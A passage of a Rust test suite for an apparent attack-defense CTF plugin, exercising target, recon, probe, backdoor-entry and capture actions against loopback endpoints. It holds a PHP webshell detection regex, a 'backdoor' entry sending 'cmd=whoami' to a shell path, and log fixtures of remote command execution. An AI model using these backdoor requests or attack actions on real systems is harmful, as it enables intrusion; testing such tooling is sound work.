        serde_json::from_str(&r.content).unwrap_or_else(|e| panic!("payload 不可解: {e}"))
    };
    let err = |st: &PluginState, args: &str| -> String {
        let r = call_tool(st, args);
        assert!(r.is_error, "args={args} 应被拒绝: {}", r.content);
        r.content
    };

    // target_list：首装只有本机。
    let v = ok(&st, r#"{"action":"target_list"}"#);
    assert_eq!(v["targets"].as_array().unwrap().len(), 1);
    assert_eq!(v["current_target"], "local");

    // target_add 拒绝面 + 成功面（payload 信封 + 句柄回带）。
    assert!(err(&st, r#"{"action":"target_add"}"#).contains("name"));
    assert!(err(&st, r#"{"action":"target_add","name":"TeamA"}"#).contains("host"));
    assert!(err(&st, r#"{"action":"target_add","name":7,"host":"h"}"#).contains("字符串"));
    let v = ok(
        &st,
        r#"{"action":"target_add","name":"TeamA","host":"10.0.0.1:80"}"#,
    );
    assert_eq!(v["added"], true);
    let tid = v["target"]["target_id"].as_str().unwrap().to_string();
    assert_eq!(v["target"]["name"], "TeamA");
    assert!(
        err(
            &st,
            r#"{"action":"target_add","name":"TeamA","host":"1.2.3.4"}"#
        )
        .contains("重名")
    );

    // 选定远端 → 文件级扫描诚实拒；选回本机 → 扫描照常。
    ok(
        &st,
        &format!(r#"{{"action":"target_select","target_id":"{tid}"}}"#),
    );
    assert!(err(&st, r#"{"action":"scan_start"}"#).contains("本机"));
    ok(&st, r#"{"action":"target_select","target_id":"local"}"#);
    let v = ok(&st, r#"{"action":"scan_start"}"#);
    let scan_id = v["scan_id"].as_str().unwrap().to_string();
    wait_scan_done(&st, &scan_id);

    // 目标面硬闸经工具臂：本机禁用/移除拒；不存在报缺；移除终态闸。
    assert!(err(&st, r#"{"action":"target_disable","target_id":"local"}"#).contains("本机"));
    assert!(err(&st, r#"{"action":"target_remove","target_id":"local"}"#).contains("本机"));
    assert!(err(&st, r#"{"action":"target_enable","target_id":"tgt-ghost"}"#).contains("不存在"));
    let v = ok(
        &st,
        &format!(r#"{{"action":"target_disable","target_id":"{tid}"}}"#),
    );
    assert_eq!(v["disabled"], true);
    let v = ok(
        &st,
        &format!(r#"{{"action":"target_enable","target_id":"{tid}"}}"#),
    );
    assert_eq!(v["enabled"], true);
    let v = ok(
        &st,
        &format!(r#"{{"action":"target_remove","target_id":"{tid}"}}"#),
    );
    assert_eq!(v["removed"], true);
    assert!(
        err(
            &st,
            &format!(r#"{{"action":"target_select","target_id":"{tid}"}}"#)
        )
        .contains("已移除")
    );
    assert!(
        err(
            &st,
            &format!(r#"{{"action":"target_enable","target_id":"{tid}"}}"#)
        )
        .contains("已移除")
    );

    // dataset_status：首装 idle；idle 态归档拒。
    let v = ok(&st, r#"{"action":"dataset_status"}"#);
    assert_eq!(v["state"], "idle");
    assert!(err(&st, r#"{"action":"dataset_archive"}"#).contains("仅 live 态可归档"));

    // dataset_init 入参先验（类型面在工具臂、值域面在引擎）。
    assert!(err(&st, r#"{"action":"dataset_init","label":7}"#).contains("label 必须是字符串"));
    assert!(err(&st, r#"{"action":"dataset_init","end_ms":0}"#).contains("正整数"));
    assert!(err(&st, r#"{"action":"dataset_init","end_ms":"999"}"#).contains("正整数"));
    assert!(err(&st, r#"{"action":"dataset_init","end_ms":-5}"#).contains("正整数"));
    assert!(
        err(
            &st,
            &format!(
                r#"{{"action":"dataset_init","label":"{}"}}"#,
                "标".repeat(70)
            )
        )
        .contains("≤64")
    );

    // 开赛（标签去空白）→ 归档（转 archived）→ 赛后闸经工具臂。
    let v = ok(&st, r#"{"action":"dataset_init","label":"  season-1  "}"#);
    assert_eq!(v["initialized"], true);
    assert_eq!(v["dataset"]["state"], "live");
    assert_eq!(v["dataset"]["season_label"], "season-1");
    let v = ok(&st, r#"{"action":"scan_start"}"#);
    wait_scan_done(&st, v["scan_id"].as_str().unwrap());
    let v = ok(&st, r#"{"action":"issue_list","layer":"obfuscation"}"#);
    assert_eq!(v["total"], 1, "混淆议题恰一: {}", v["items"]);
    let issue_id = v["items"][0]["issue_id"].as_str().unwrap().to_string();
    ok(
        &st,
        r#"{"action":"target_add","name":"TeamB","host":"10.0.0.2"}"#,
    );
    let v = ok(&st, r#"{"action":"dataset_archive"}"#);
    assert_eq!(v["archived"], true);
    assert_eq!(v["dataset"]["state"], "archived");
    assert!(err(&st, r#"{"action":"scan_start"}"#).contains("赛后"));
    assert!(
        err(
            &st,
            r#"{"action":"target_add","name":"TeamC","host":"10.0.0.3"}"#
        )
        .contains("赛后")
    );
    assert!(
        err(
            &st,
            &format!(r#"{{"action":"issue_rejudge","issue_id":"{issue_id}"}}"#)
        )
        .contains("赛后")
    );
    assert!(err(&st, r#"{"action":"target_enable","target_id":"local"}"#).contains("赛后"));
    // 闸外：反馈照常（updated 信封）。
    let v = ok(
        &st,
        &format!(
            r#"{{"action":"issue_feedback","issue_ids":["{issue_id}"],"feedback":"false_positive","note":"赛后复盘"}}"#
        ),
    );
    assert_eq!(v["updated"], 1);

    // 带结束边界重新开赛 → 换代空树；status.engine 投影全键。
    let v = ok(&st, r#"{"action":"dataset_init","end_ms":9999999999999}"#);
    assert_eq!(v["dataset"]["state"], "live");
    let v = ok(&st, r#"{"action":"issue_list"}"#);
    assert_eq!(v["total"], 0, "换代空树");
    let v = ok(&st, r#"{"action":"status"}"#);
    let e = &v["engine"];
    assert!(e["targets"]["targets"].as_array().is_some());
    assert_eq!(e["current_target"], "local");
    assert_eq!(e["dataset"]["state"], "live");
    assert_eq!(e["dataset"]["match_end_ms"], 9999999999999u64);
    assert_eq!(e["last_sweep"]["enabled"], true, "扫描已跑——TTL 快照在场");

    // dataset_clear：keep 类型面 + 缺省/0 面（裸三键 payload）。
    assert!(err(&st, r#"{"action":"dataset_clear","keep":-1}"#).contains("非负整数"));
    assert!(err(&st, r#"{"action":"dataset_clear","keep":"3"}"#).contains("非负整数"));
    let v = ok(&st, r#"{"action":"dataset_clear"}"#);
    assert_eq!(v["removed"], 0, "缺省 keep 3 > 2 代归档：零删");
    assert_eq!(v["kept"], 2);
    assert_eq!(v["errors"].as_array().unwrap().len(), 0);
    let v = ok(&st, r#"{"action":"dataset_clear","keep":0}"#);
    assert_eq!(v["removed"], 2);
    assert_eq!(v["kept"], 0);

    // 急停罩全部子动作（读面也拒——插件拒绝新受理）。
    st.emergency.store(true, Ordering::SeqCst);
    for args in [
        r#"{"action":"target_list"}"#,
        r#"{"action":"dataset_status"}"#,
        r#"{"action":"dataset_init"}"#,
    ] {
        assert!(err(&st, args).contains("急停冻结"), "args={args}");
    }
    st.emergency.store(false, Ordering::SeqCst);
}

/// 清单自洽（分发臂全覆盖）：action 枚举每一项都有真实分发臂（不落
/// 未知 action）；缺 action 报错逐字列出全部子动作；未知 action 逐字点名。
#[test]
fn every_declared_action_has_dispatch_arm() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);

    let list = crate::native_plugin::parse_tools_list(crate::TOOLS_LIST_JSON)
        .expect("TOOLS_LIST_JSON 必须过契约校验器");
    let actions: Vec<String> = list[0].parameters["properties"]["action"]["enum"]
        .as_array()
        .unwrap()
        .iter()
        .map(|v| v.as_str().unwrap().to_string())
        .collect();
    assert_eq!(actions.len(), 96, "枚举数量哨兵——增子动作同步本文档");

    // 每个枚举项都进真分发臂：报错只许是参数级（缺句柄/值域），不许是
    // 路由级（未知 action / 缺 action 参数）。
    for a in &actions {
        let r = call_tool(&st, &format!(r#"{{"action":"{a}"}}"#));
        assert!(
            !r.content.contains("未知 action"),
            "action={a} 落了未知路由"
        );
        assert!(
            !r.content.contains("缺少 action 参数"),
            "action={a} 被当成缺参"
        );
    }

    // 缺 action：报错逐字列出全部子动作（与枚举同源）。
    let r = call_tool(&st, "{}");
    let expected = format!(
        "缺少 action 参数（{} 子动作：{}）",
        actions.len(),
        actions.join("/")
    );
    assert!(r.is_error);
    assert_eq!(r.content, expected, "缺 action 文案与枚举清单必须逐字一致");

    // 未知 action：逐字点名。
    let r = call_tool(&st, r#"{"action":"scan"}"#);
    assert!(r.is_error);
    assert_eq!(r.content, "未知 action: scan");
}

/// 行动记录回读（event_list 臂）：轮转代 + 当前代合并、最新优先、limit
/// 截页 + has_more、类型前缀过滤、before_seq 游标翻页。
#[test]
fn event_list_reads_ledger_with_filter_and_cursor() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop.clone());
    let ok = |st: &PluginState, args: &str| -> serde_json::Value {
        let r = call_tool(st, args);
        assert!(!r.is_error, "args={args} 应成功: {}", r.content);
        serde_json::from_str(&r.content).unwrap_or_else(|e| panic!("payload 不可解: {e}"))
    };
    let paths = crate::store::StorePaths::new(&env.data_dir);
    std::fs::create_dir_all(&paths.attack_dir).unwrap();
    // 轮转代（seq 1-3）+ 当前代（seq 4-7）——装载序 = 轮转代在前。
    std::fs::write(
        paths.events_rotated_file(),
        concat!(
            r#"{"seq":1,"ts_ms":1,"type":"cs.connected","payload":{"peer":"p1"}}"#,
            "\n",
            r#"{"seq":2,"ts_ms":2,"type":"cs.exec","payload":{"cmd":"a"}}"#,
            "\n",
            r#"{"seq":3,"ts_ms":3,"type":"flag.submitted","payload":{}}"#,
            "\n",
        ),
    )
    .unwrap();
    std::fs::write(
        paths.events_file(),
        concat!(
            r#"{"seq":4,"ts_ms":4,"type":"cs.exec","payload":{"cmd":"b"}}"#,
            "\n",
            r#"{"seq":5,"ts_ms":5,"type":"cs.exec","payload":{"cmd":"c"}}"#,
            "\n",
            r#"{"seq":6,"ts_ms":6,"type":"payload.pulled","payload":{}}"#,
            "\n",
            r#"{"seq":7,"ts_ms":7,"type":"cs.connected","payload":{"peer":"p2"}}"#,
            "\n",
        ),
    )
    .unwrap();
    let seqs = |v: &serde_json::Value| -> Vec<u64> {
        v["items"]
            .as_array()
            .unwrap()
            .iter()
            .map(|x| x["seq"].as_u64().unwrap())
            .collect()
    };
    // 全量：跨代合并 + 最新优先。
    let v = ok(&st, r#"{"action":"event_list"}"#);
    assert_eq!(v["total_matched"], 7, "{}", v);
    assert_eq!(v["returned"], 7);
    assert_eq!(v["has_more"], false);
    assert_eq!(seqs(&v), vec![7, 6, 5, 4, 3, 2, 1]);
    // limit 截页：最新 3 条 + has_more + oldest_seq 游标。
    let v = ok(&st, r#"{"action":"event_list","limit":3}"#);
    assert_eq!(seqs(&v), vec![7, 6, 5]);
    assert_eq!(v["has_more"], true);
    assert_eq!(v["oldest_seq"], 5);
    // 游标翻页：从 seq<5 续读。
    let v = ok(&st, r#"{"action":"event_list","limit":3,"before_seq":5}"#);
    assert_eq!(seqs(&v), vec![4, 3, 2]);
    assert_eq!(v["has_more"], true);
    // 类型前缀过滤（cs. 命中 connected×2 + exec×3）。
    let v = ok(&st, r#"{"action":"event_list","type":"cs."}"#);
    assert_eq!(v["total_matched"], 5, "{}", v);
    assert_eq!(seqs(&v), vec![7, 5, 4, 2, 1]);
    // 过滤 + 游标叠加。
    let v = ok(
        &st,
        r#"{"action":"event_list","type":"cs.","before_seq":5}"#,
    );
    assert_eq!(seqs(&v), vec![4, 2, 1]);
    // 空账本（未写文件）诚实零。
    let env2 = make_env();
    let st2 = plugin_state(&env2, Some(fake_llm_success), estop.clone());
    let v = ok(&st2, r#"{"action":"event_list"}"#);
    assert_eq!(v["total_matched"], 0);
    assert_eq!(v["items"].as_array().unwrap().len(), 0);
}

// ---------------------------------------------------------------------------
// 批次 B 子动作面（侦察五 + 探测二）
// ---------------------------------------------------------------------------

/// 侦察种子四件写入（指纹后缀 + 敏感 content_regex + 端口族 + 命令表）。
fn write_tool_recon_seeds(env: &TestEnv) -> u16 {
    let dir = env.config_dir.join("recon");
    std::fs::create_dir_all(&dir).unwrap();
    // 端口 B：绑得端口号后 drop（确定性 closed 探测面）。
    let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = l.local_addr().unwrap().port();
    drop(l);
    std::fs::write(
        dir.join("fingerprints.json"),
        serde_json::json!({
            "table_version": 1,
            "markers": [{"kind": "lang", "name": "PHP",
                         "match": {"type": "suffix", "value": ".php"}}]
        })
        .to_string(),
    )
    .unwrap();
    std::fs::write(
        dir.join("sensitive.json"),
        serde_json::json!({
            "table_version": 1,
            "checks": [{"kind": "webshell", "reason": "PHP 一句话木马",
                        "match": {"type": "content_regex",
                                  "value": "eval\\s*\\(\\s*\\$_(POST|GET|REQUEST)"}}]
        })
        .to_string(),
    )
    .unwrap();
    std::fs::write(
        dir.join("probe_ports.json"),
        serde_json::json!({
            "table_version": 1,
            "banner_grace_ms": 1000,
            "connect_timeout_ms": 4000,
            "families": [{"port": port, "service": "http", "default": true, "banner": false}]
        })
        .to_string(),
    )
    .unwrap();
    std::fs::write(
        dir.join("recon_commands.json"),
        serde_json::json!({
            "table_version": 1,
            "commands": [{"service": "http",
                          "windows": "curl.exe -I http://<host>:<port>/",
                          "linux": "curl -I http://<host>:<port>/"}]
        })
        .to_string(),
    )
    .unwrap();
    port
}

/// 批次 B 子动作工具臂全链：recon_run 信封（{run, snapshot}）/清单/详情/
/// diff/tables 数据面 + probe 两动作（本机拒/未知目标拒/ports 类型面/
/// 空数组拒/真探测 closed 行/史册摘要）。
#[test]
fn recon_probe_subactions_end_to_end() {
    let env = make_env();
    let closed_port = write_tool_recon_seeds(&env);
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);
    let ok = |st: &PluginState, args: &str| -> serde_json::Value {
        let r = call_tool(st, args);
        assert!(!r.is_error, "args={args} 应成功: {}", r.content);
        serde_json::from_str(&r.content).unwrap_or_else(|e| panic!("payload 不可解: {e}"))
    };
    let err = |st: &PluginState, args: &str| -> String {
        let r = call_tool(st, args);
        assert!(r.is_error, "args={args} 应被拒绝: {}", r.content);
        r.content
    };

    // recon_run：信封形态 {run: true, snapshot}（上层 UI 直取两键）。
    let v = ok(&st, r#"{"action":"recon_run"}"#);
    assert_eq!(v["run"], true);
    let recon_id = v["snapshot"]["recon_id"].as_str().unwrap().to_string();
    assert!(recon_id.starts_with("rec-"));
    assert_eq!(v["snapshot"]["sensitive"].as_array().unwrap().len(), 1);
    assert!(
        v["snapshot"]["sensitive"][0]["snippet"]
            .as_str()
            .unwrap()
            .contains("***"),
        "工具臂透传的快照保留脱敏形态"
    );

    // recon_list / recon_get / recon_diff / recon_tables。
    let v = ok(&st, r#"{"action":"recon_list"}"#);
    assert_eq!(v["total"], 1);
    assert!(err(&st, r#"{"action":"recon_get"}"#).contains("recon_id"));
    assert!(
        err(&st, r#"{"action":"recon_get","recon_id":"rec-ghost"}"#).contains("侦察快照不存在")
    );
    let v = ok(
        &st,
        &format!(r#"{{"action":"recon_get","recon_id":"{recon_id}"}}"#),
    );
    assert_eq!(v["file_lines_count"], 2, "shell1/shell2 进结构摘要");
    assert!(err(&st, r#"{"action":"recon_diff","recon_id":"x"}"#).contains("baseline_id"));
    let v = ok(
        &st,
        &format!(r#"{{"action":"recon_diff","baseline_id":"{recon_id}","recon_id":"{recon_id}"}}"#),
    );
    assert_eq!(v["tree_changed"], false, "自 diff 零变化");
    let v = ok(&st, r#"{"action":"recon_tables"}"#);
    assert_eq!(
        v["fingerprints"]["markers"].as_array().unwrap().len(),
        1,
        "数据面直读指纹表"
    );
    assert_eq!(v["commands"]["commands"].as_array().unwrap().len(), 1);

    // probe_get：本机拒（缺省目标 = 当前本机）。
    assert!(err(&st, r#"{"action":"probe_get"}"#).contains("本机"));
    assert!(err(&st, r#"{"action":"probe_run"}"#).contains("本机"));

    // probe_run 拒绝面：未知目标 / ports 类型面（工具臂先验，先于引擎闸）。
    assert!(err(&st, r#"{"action":"probe_run","target_id":"tgt-ghost"}"#).contains("不存在"));
    assert!(
        err(
            &st,
            r#"{"action":"probe_run","target_id":"local","ports":[70000]}"#
        )
        .contains("0-65535"),
        "越界端口类型面拒"
    );
    assert!(
        err(
            &st,
            r#"{"action":"probe_run","target_id":"local","ports":["80"]}"#
        )
        .contains("端口整数数组"),
        "非整数元素拒"
    );

    // 真探测：远端目标 + 缺省族（closed loopback 端口）→ closed 行 + 史册。
    let v = ok(
        &st,
        r#"{"action":"target_add","name":"TeamA","host":"127.0.0.1"}"#,
    );
    let tid = v["target"]["target_id"].as_str().unwrap().to_string();

    // 显式空数组：点名（要么不传用缺省族要么给端口）。
    assert!(
        err(
            &st,
            &format!(r#"{{"action":"probe_run","target_id":"{tid}","ports":[]}}"#)
        )
        .contains("空数组"),
        "显式空数组点名"
    );
    let v = ok(
        &st,
        &format!(r#"{{"action":"probe_run","target_id":"{tid}"}}"#),
    );
    assert_eq!(v["rows"].as_array().unwrap().len(), 1);
    assert_eq!(v["rows"][0]["port"], closed_port);
    assert_eq!(v["rows"][0]["status"], "closed");
    assert_eq!(v["reset_suspected"], false, "首测无基线");
    let v = ok(
        &st,
        &format!(r#"{{"action":"probe_get","target_id":"{tid}"}}"#),
    );
    assert_eq!(v["history_count"], 1);
    assert_eq!(v["latest"]["rows"].as_array().unwrap().len(), 1);
    assert_eq!(v["history"][0]["closed"], 1, "史册摘要 closed 计数");
}

// ---------------------------------------------------------------------------
// 批次 C：入口八臂 + 缴获三臂全链（工具臂契约——分发 + 引擎守卫 + store 往返
// + loopback 真探活/真重发 + estop 闸）。
// ---------------------------------------------------------------------------

/// 读齐「头 + Content-Length 声明体」再回话的 loopback 端点，返回 (url,
/// 原始请求收集句柄)。形态纪律（与 http_client/tests.rs 同款）：单读+drop
/// 会留未读字节触发 RST 掐死响应；等 EOF 则 keep-alive 下两边互等死锁。
fn spawn_capture_endpoint(response: &'static str) -> (String, std::thread::JoinHandle<String>) {
    use std::io::{Read, Write};
    let listener = std::net::TcpListener::bind("127.0.0.1:0").expect("loopback bind 失败");
    let addr = listener.local_addr().expect("local_addr 失败");
    let handle = std::thread::spawn(move || {
        let (mut sock, _) = listener.accept().expect("accept 失败");
        let mut buf = Vec::new();
        let mut tmp = [0u8; 4096];
        loop {
            let hend = buf.windows(4).position(|w| w == b"\r\n\r\n");
            let body_needed = match hend {
                None => None,
                Some(h) => {
                    let head = String::from_utf8_lossy(&buf[..h]).to_ascii_lowercase();
                    Some(
                        head.lines()
                            .find_map(|l| l.strip_prefix("content-length:"))
                            .and_then(|v| v.trim().parse::<usize>().ok())
                            .unwrap_or(0),
                    )
                }
            };
            if let (Some(h), Some(need)) = (hend, body_needed)
                && buf.len() - h - 4 >= need
            {
                break;
            }
            let n = sock.read(&mut tmp).unwrap_or(0);
            if n == 0 {
                break;
            }
            buf.extend_from_slice(&tmp[..n]);
        }
        let _ = sock.write_all(response.as_bytes());
        let _ = sock.flush();
        String::from_utf8_lossy(&buf).to_string()
    });
    (format!("http://{addr}/"), handle)
}

#[test]
fn entry_capture_subactions_end_to_end() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop.clone());
    let ok = |st: &PluginState, args: &str| -> serde_json::Value {
        let r = call_tool(st, args);
        assert!(!r.is_error, "args={args} 应成功: {}", r.content);
        serde_json::from_str(&r.content).unwrap_or_else(|e| panic!("payload 不可解: {e}"))
    };
    let err = |st: &PluginState, args: &str| -> String {
        let r = call_tool(st, args);
        assert!(r.is_error, "args={args} 应被拒绝: {}", r.content);
        r.content
    };
    let b64s = |s: &str| -> String {
        use base64::Engine as _;
        base64::engine::general_purpose::STANDARD.encode(s)
    };

    // --- 域检拒绝面（工具臂直通引擎守卫，分发不吞错）。
    assert!(
        err(
            &st,
            r#"{"action":"entry_add","kind":"wrong","title":"t","url":"http://x/"}"#
        )
        .contains("未知入口形态")
    );
    assert!(
        err(
            &st,
            r#"{"action":"entry_add","kind":"entry","title":"t","url":"ftp://x/"}"#
        )
        .contains("http(s)")
    );
    assert!(
        err(
            &st,
            r#"{"action":"entry_add","kind":"entry","title":"t","url":"http://x/","method":"TRACE"}"#
        )
        .contains("method 非法"),
        "白名单外方法拒（token 合法≠业务允许）"
    );
    assert!(
        err(
            &st,
            r#"{"action":"entry_add","kind":"entry","title":"t","url":"http://x/","headers":{"A":1}}"#
        )
        .contains("值必须是字符串"),
        "headers 值非字符串拒"
    );

    // --- entry_add → list → get：默认目标挂载 + 投影/全量面差异。
    let v = ok(
        &st,
        r#"{"action":"entry_add","kind":"backdoor","title":"内存马","url":"http://10.0.0.9/u.php","method":"post","headers":{"X-Gc":"1"},"body":"cmd=whoami"}"#,
    );
    assert_eq!(v["added"], true);
    let ent_id = v["entry"]["entry_id"].as_str().unwrap().to_string();
    assert!(ent_id.starts_with("ent-"));
    assert_eq!(v["entry"]["method"], "POST", "方法大写归一");
    assert_eq!(v["entry"]["origin"], "manual", "手工建入口来源标记");
    assert_eq!(
        v["entry"]["probe"]["status"], "unknown",
        "新入口探活态 unknown"
    );
    let v = ok(
        &st,
        r#"{"action":"entry_add","kind":"entry","title":"备用口","url":"http://10.0.0.9/admin.php"}"#,
    );
    let ent2 = v["entry"]["entry_id"].as_str().unwrap().to_string();

    let v = ok(&st, r#"{"action":"entry_list"}"#);
    assert_eq!(v["count"], 2);
    assert!(
        v["items"][0].get("headers").is_none() && v["items"][0].get("probe_fp").is_none(),
        "列表面不出 headers 全量/指纹（详情面专属）"
    );
    assert!(v["items"][0]["notes_count"].is_u64());
    let v = ok(&st, r#"{"action":"entry_list","kind":"backdoor"}"#);
    assert_eq!(v["count"], 1, "kind 过滤");
    assert_eq!(v["items"][0]["entry_id"].as_str().unwrap(), ent_id);
    assert!(
        err(&st, r#"{"action":"entry_list","kind":"ghost"}"#).contains("未知入口形态"),
        "未知 kind 过滤拒"
    );
    let v = ok(
        &st,
        &format!(r#"{{"action":"entry_get","entry_id":"{ent_id}"}}"#),
    );
    assert_eq!(v["headers"]["X-Gc"], "1");
    assert_eq!(v["body_template"], "cmd=whoami");
    assert_eq!(
        v["probe_fp"].as_str().unwrap().len(),
        32,
        "探活绑定指纹 32 字符 md5 hex"
    );
    assert!(err(&st, r#"{"action":"entry_get","entry_id":"ent-ghost"}"#).contains("入口不存在"));

    // --- entry_probe 真 alive（loopback 200）→ 非绑定场编辑不重置。
    let (alive_url, _) = spawn_capture_endpoint("HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok");
    let v = ok(
        &st,
        &format!(r#"{{"action":"entry_add","kind":"entry","title":"探活靶","url":"{alive_url}"}}"#),
    );
    let probe_ent = v["entry"]["entry_id"].as_str().unwrap().to_string();
    let v = ok(
        &st,
        &format!(r#"{{"action":"entry_probe","entry_id":"{probe_ent}"}}"#),
    );
    assert_eq!(v["invalidated"], false);
    assert_eq!(v["probe"]["status"], "alive");
    assert_eq!(v["probe"]["http_code"], 200);
    let fp_before = {
        let v = ok(
            &st,
            &format!(r#"{{"action":"entry_get","entry_id":"{probe_ent}"}}"#),
        );
        v["probe_fp"].as_str().unwrap().to_string()
    };
    let v = ok(
        &st,
        &format!(r#"{{"action":"entry_update","entry_id":"{probe_ent}","title":"探活靶改名"}}"#),
    );
    assert_eq!(v["updated"], true);
    assert_eq!(v["entry"]["title"], "探活靶改名");
    assert_eq!(
        v["entry"]["probe"]["status"], "alive",
        "title 非绑定场——探活态保留"
    );

    // --- 绑定场编辑（url）→ 探活态重置 unknown + 指纹变 → 再探 closed = dead。
    let listener = std::net::TcpListener::bind("127.0.0.1:0").expect("bind 失败");
    let dead_url = format!("http://{}/", listener.local_addr().unwrap());
    drop(listener);
    let v = ok(
        &st,
        &format!(r#"{{"action":"entry_update","entry_id":"{probe_ent}","url":"{dead_url}"}}"#),
    );
    assert_eq!(
        v["entry"]["probe"]["status"], "unknown",
        "url 绑定场变更——编辑即失效"
    );
    assert_ne!(
        v["entry"]["probe_fp"].as_str().unwrap(),
        fp_before,
        "指纹随绑定场变更"
    );
    let v = ok(
        &st,
        &format!(r#"{{"action":"entry_probe","entry_id":"{probe_ent}"}}"#),
    );
    assert_eq!(v["probe"]["status"], "dead");
    assert!(
        v["probe"]["error"].as_str().unwrap().contains("请求失败"),
        "传输失败诚实原因链: {:?}",
        v["probe"]["error"]
    );

    // --- entry_send：entry 预填（POST 体+头到达服务端）→ 覆盖 → 拒绝面。
    let (send_url, raw_rx) =
        spawn_capture_endpoint("HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok");
    let v = ok(
        &st,
        &format!(
            r#"{{"action":"entry_add","kind":"entry","title":"发送靶","url":"{send_url}","method":"POST","headers":{{"X-Gc-Send":"prefill"}},"body":"orig-body"}}"#
        ),
    );
    let send_ent = v["entry"]["entry_id"].as_str().unwrap().to_string();
    let v = ok(
        &st,
        &format!(r#"{{"action":"entry_send","entry_id":"{send_ent}"}}"#),
    );
    assert_eq!(v["code"], 200);
    assert!(v["latency_ms"].is_u64());
    let raw = raw_rx.join().expect("端点线程应正常退出");
    assert!(raw.contains("orig-body"), "预填体应到达服务端，实际: {raw}");
    assert!(
        raw.to_ascii_lowercase().contains("x-gc-send: prefill"),
        "预填头应到达服务端，实际: {raw}"
    );
    // 覆盖：换 GET + 换体（编辑器改哪段发哪段）。
    let (send_url2, raw_rx2) =
        spawn_capture_endpoint("HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok");
    let v = ok(
        &st,
        &format!(
            r#"{{"action":"entry_send","entry_id":"{send_ent}","method":"GET","url":"{send_url2}","body":"override-body"}}"#
        ),
    );
    assert_eq!(v["code"], 200);
    let raw = raw_rx2.join().expect("端点线程应正常退出");
    assert!(
        raw.contains("override-body"),
        "覆盖体应到达服务端，实际: {raw}"
    );
    // 拒绝面：ghost 预填 / 无 url 自由面 / 传输失败诚实。
    assert!(err(&st, r#"{"action":"entry_send","entry_id":"ent-ghost"}"#).contains("入口不存在"));
    assert!(
        err(&st, r#"{"action":"entry_send"}"#).contains("url 不能为空"),
        "无预填自由面必须显式给 url"
    );
    assert!(
        err(
            &st,
            &format!(r#"{{"action":"entry_send","entry_id":"{send_ent}","url":"{dead_url}"}}"#)
        )
        .contains("请求失败"),
        "重发传输失败诚实报错"
    );

    // --- estop 罩探活/重发（分发入口急停闸先拦——引擎层同款闸是纵深防御）。
    estop.store(true, std::sync::atomic::Ordering::SeqCst);
    assert!(
        err(
            &st,
            &format!(r#"{{"action":"entry_probe","entry_id":"{probe_ent}"}}"#)
        )
        .contains("急停冻结中"),
        "探活是主动网络行为——急停期拒绝新受理"
    );
    assert!(
        err(
            &st,
            &format!(r#"{{"action":"entry_send","entry_id":"{send_ent}"}}"#)
        )
        .contains("急停冻结中")
    );
    estop.store(false, std::sync::atomic::Ordering::SeqCst);

    // --- entry_note：注记 + 认领单向 + 无操作拒。
    let v = ok(
        &st,
        &format!(
            r#"{{"action":"entry_note","entry_id":"{ent2}","note":"已留后门样本","claim":true}}"#
        ),
    );
    assert_eq!(v["noted"], true);
    assert_eq!(v["entry"]["claimed"], true, "认领单向生效");
    assert_eq!(
        v["entry"]["notes"].as_array().unwrap().len(),
        1,
        "note 臂回全量面（notes 数组在场）"
    );
    let v = ok(
        &st,
        &format!(r#"{{"action":"entry_get","entry_id":"{ent2}"}}"#),
    );
    assert_eq!(v["notes"][0], "已留后门样本");
    assert!(
        err(
            &st,
            &format!(r#"{{"action":"entry_note","entry_id":"{ent2}"}}"#)
        )
        .contains("无操作调用拒绝"),
        "注记空且不认领 = 无操作"
    );

    // --- entry_delete：真删 + 缺席拒。
    let v = ok(
        &st,
        &format!(r#"{{"action":"entry_delete","entry_id":"{ent2}"}}"#),
    );
    assert_eq!(v["deleted"], true);
    assert!(
        err(
            &st,
            &format!(r#"{{"action":"entry_delete","entry_id":"{ent2}"}}"#)
        )
        .contains("入口不存在"),
        "缺席再删不幂等假成功"
    );
    let v = ok(&st, r#"{"action":"entry_list"}"#);
    assert_eq!(v["count"], 3, "删一个剩三个（内存马/探活靶/发送靶）");

    // --- capture_add → list：域检 + sanitize + 旁车入库。
    assert!(
        err(
            &st,
            &format!(
                r#"{{"action":"capture_add","kind":"wrong","name":"a","content_b64":"{}"}}"#,
                b64s("x")
            )
        )
        .contains("未知缴获形态")
    );
    assert!(
        err(
            &st,
            &format!(
                r#"{{"action":"capture_add","kind":"file","name":"a","content_b64":"{}","source":"ghost"}}"#,
                b64s("x")
            )
        )
        .contains("未知缴获来源")
    );
    assert!(
        err(
            &st,
            r#"{"action":"capture_add","kind":"file","name":"a","content_b64":"!!not-b64!!"}"#
        )
        .contains("content_b64 非法 base64")
    );
    assert!(
        err(
            &st,
            r#"{"action":"capture_add","kind":"file","name":"a","content_b64":""}"#
        )
        .contains("缴获内容为空")
    );
    assert!(
        err(
            &st,
            &format!(
                r#"{{"action":"capture_add","kind":"file","name":"///","content_b64":"{}"}}"#,
                b64s("x")
            )
        )
        .contains("sanitize 后为空"),
        "全下划线缴获名拒"
    );
    let v = ok(
        &st,
        &format!(
            r#"{{"action":"capture_add","kind":"file","name":"审计_日志.txt","content_b64":"{}","note":"从靶机拖回"}}"#,
            b64s("audit-log-content")
        ),
    );
    assert_eq!(v["stored"], true);
    let cap_id = v["capture"]["capture_id"].as_str().unwrap().to_string();
    assert!(cap_id.starts_with("cap-"));
    assert_eq!(v["capture"]["status"], "stored");
    assert_eq!(
        v["capture"]["name"], "审计_日志.txt",
        "CJK 名 sanitize 保留"
    );
    let v = ok(&st, r#"{"action":"capture_list"}"#);
    assert_eq!(v["count"], 1);
    assert_eq!(v["items"][0]["status"], "stored");
    assert_eq!(v["items"][0]["note"], "从靶机拖回");

    // --- capture_confirm：url 必填 → 确认转入口（origin=capture + 回填）→ 重复拒。
    assert!(
        err(
            &st,
            &format!(r#"{{"action":"capture_confirm","capture_id":"{cap_id}"}}"#)
        )
        .contains("缺少必填字符串参数: url"),
        "缴获是证据，入口是行动句柄——转换时必须点名地址"
    );
    let v = ok(
        &st,
